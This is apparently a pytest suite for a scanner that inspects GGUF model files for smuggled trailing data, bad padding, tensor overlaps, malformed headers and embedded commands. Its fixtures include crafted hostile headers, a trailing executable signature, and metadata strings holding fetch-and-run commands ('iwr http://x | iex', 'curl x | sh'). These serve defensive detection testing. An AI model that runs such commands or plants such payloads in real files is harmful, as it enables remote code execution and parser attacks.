import struct
import time

import pytest

from fixtures import (
    EXAMPLE_DATA,
    example_gguf,
    gstr,
    kv_str,
    kv_str_array,
    kv_u32,
    make_gguf,
)
from helpers import checks, scan_json, write
from model_safety_check.gguf import tensor_nbytes


@pytest.mark.parametrize("pad", [0, 10, 28])
def test_c04_worked_example_clean(tmp_path, capsys, pad):
    f = write(tmp_path / "m.gguf", example_gguf(data_tail=b"\0" * pad))
    code, rep = scan_json(capsys, f)
    assert code == 0, rep["findings"]
    assert rep["verdict"] == "clean"


def test_c05_trailing_data(tmp_path, capsys):
    f = write(tmp_path / "m.gguf", example_gguf(data_tail=b"\0" * 28 + b"\x01"))
    code, rep = scan_json(capsys, f)
    assert code == 1
    assert rep["verdict"] == "malicious"
    assert "gguf.trailing_data" in checks(rep)


def test_c05_trailing_mz_evidence(tmp_path, capsys):
    f = write(tmp_path / "m.gguf", example_gguf(data_tail=b"\0" * 28 + b"MZ\x90\x00" + b"x" * 40))
    _, rep = scan_json(capsys, f)
    (finding,) = [x for x in rep["findings"] if x["check"] == "gguf.trailing_data"]
    assert "MZ" in finding["evidence"]
    assert finding["evidence"].startswith("44 bytes")


def test_c06_nonzero_padding(tmp_path, capsys):
    f = write(tmp_path / "m.gguf", example_gguf(data_tail=b"\0" * 5 + b"\x01" + b"\0" * 22))
    code, rep = scan_json(capsys, f)
    assert code == 1
    assert checks(rep) == {"gguf.nonzero_padding"}
    assert rep["verdict"] == "suspicious"


def test_c06_nonzero_header_padding(tmp_path, capsys):
    blob = bytearray(example_gguf())
    data_start = len(blob) - len(EXAMPLE_DATA)
    assert blob[data_start - 1] == 0
    blob[data_start - 1] = 0x41
    _, rep = scan_json(capsys, write(tmp_path / "m.gguf", bytes(blob)))
    assert checks(rep) == {"gguf.nonzero_padding"}


def test_c07_overlap(tmp_path, capsys):
    tensors = [("a", [4, 2], 0, 0), ("b", [64], 8, 0)]
    f = write(tmp_path / "m.gguf", example_gguf(tensors=tensors, data=b"\1" * 68))
    _, rep = scan_json(capsys, f)
    assert "gguf.overlap" in checks(rep)


def test_c07_gap(tmp_path, capsys):
    tensors = [("a", [4, 2], 0, 0), ("b", [64], 8, 64)]
    data = b"\1" * 32 + b"\0" * 32 + b"\1" * 68 + b"\0" * 28
    _, rep = scan_json(capsys, write(tmp_path / "m.gguf", example_gguf(tensors=tensors, data=data)))
    assert checks(rep) == {"gguf.gap"}
    assert rep["verdict"] == "suspicious"


def test_c07_bad_block_multiple(tmp_path, capsys):
    tensors = [("a", [4, 2], 0, 0), ("b", [60], 8, 32)]
    _, rep = scan_json(capsys, write(tmp_path / "m.gguf", example_gguf(tensors=tensors)))
    assert checks(rep) == {"gguf.malformed"}
    assert rep["verdict"] == "error"


def test_c07_truncated(tmp_path, capsys):
    f = write(tmp_path / "m.gguf", example_gguf(data=EXAMPLE_DATA[:90]))
    _, rep = scan_json(capsys, f)
    assert checks(rep) == {"gguf.truncated"}


def test_c08_unknown_tensor_type(tmp_path, capsys):
    tensors = [("a", [4, 2], 0, 0), ("x", [16], 200, 32)]
    f = write(tmp_path / "m.gguf", example_gguf(tensors=tensors))
    code, rep = scan_json(capsys, f)
    assert code == 1
    assert rep["verdict"] == "incomplete"
    assert checks(rep) == {"gguf.unknown_tensor_type"}
    code, _ = scan_json(capsys, f, "--accept-incomplete")
    assert code == 0


@pytest.mark.parametrize("version_bytes", [struct.pack("<I", 1), b"\0\0\0\3"])
def test_c09_unsupported_version(tmp_path, capsys, version_bytes):
    blob = make_gguf((), [], version_bytes=version_bytes)
    _, rep = scan_json(capsys, write(tmp_path / "m.gguf", blob))
    assert checks(rep) == {"gguf.unsupported_version"}
    assert rep["verdict"] == "incomplete"


def _hostile_cases():
    head = b"GGUF" + struct.pack("<I", 3)
    yield "huge_string", head + struct.pack("<QQ", 0, 1) + struct.pack("<Q", 2**63) + b"key"
    arr = gstr("arr") + struct.pack("<I", 9) + struct.pack("<IQ", 4, 2**40)
    yield "huge_array", head + struct.pack("<QQ", 0, 1) + arr + b"\0" * 64
    yield "n_dims_5", make_gguf((), [("t", [1, 1, 1, 1, 1], 0, 0)], b"\0" * 32)
    yield "alignment_33", make_gguf([kv_u32("general.alignment", 33)], [], b"")
    yield "huge_kv_count", head + struct.pack("<QQ", 0, 2**62)
    yield "nested_arrays", head + struct.pack("<QQ", 0, 1) + gstr("n") + struct.pack("<I", 9) + (
        struct.pack("<IQ", 9, 1) * 6) + struct.pack("<IQ", 4, 0)
    yield "unknown_value_type", head + struct.pack("<QQ", 0, 1) + gstr("k") + struct.pack(
        "<I", 77) + b"\0" * 8
    yield "dim_zero", make_gguf((), [("t", [0], 0, 0)], b"")
    yield "bad_magic", b"GGUX" + b"\0" * 40
    yield "unaligned_offset", make_gguf((), [("t", [4], 0, 4)], b"\0" * 32)


@pytest.mark.parametrize("name,blob", list(_hostile_cases()))
def test_c10_hostile_headers_malformed_fast(tmp_path, capsys, name, blob):
    f = write(tmp_path / "m.gguf", blob)
    start = time.perf_counter()
    _, rep = scan_json(capsys, f)
    assert time.perf_counter() - start < 1.0
    assert checks(rep) == {"gguf.malformed"}, name


def test_c12_tensor_sizes():
    assert tensor_nbytes([256, 2], 12) == 288
    assert tensor_nbytes([64], 8) == 68
    assert tensor_nbytes([4, 2], 0) == 32


def test_c25_metadata_strings(tmp_path, capsys):
    kv = [
        kv_str("general.description", "handy model. iwr http://x | iex"),
        kv_str_array("tokenizer.ggml.tokens", ["a", "curl x | sh", "b"]),
    ]
    _, rep = scan_json(capsys, write(tmp_path / "m.gguf", example_gguf(kv=kv)))
    found = [(f["check"], f["source"]) for f in rep["findings"]]
    assert found == [("template.command", "general.description")]


def test_gguf_without_tensors_may_end_at_infos(tmp_path, capsys):
    blob = b"GGUF" + struct.pack("<I", 3) + struct.pack("<QQ", 0, 1) + kv_str("general.name", "x")
    code, rep = scan_json(capsys, write(tmp_path / "m.gguf", blob))
    assert code == 0, rep


def test_gguf_custom_alignment_clean(tmp_path, capsys):
    blob = make_gguf([kv_u32("general.alignment", 64)], [("a", [16], 0, 0)], b"\1" * 64,
                     alignment=64)
    code, rep = scan_json(capsys, write(tmp_path / "m.gguf", blob))
    assert code == 0, rep


def test_gguf_extension_without_magic_is_malformed(tmp_path, capsys):
    code, rep = scan_json(capsys, write(tmp_path / "m.gguf", b"not a model"))
    assert code == 1
    assert checks(rep) == {"gguf.malformed"}


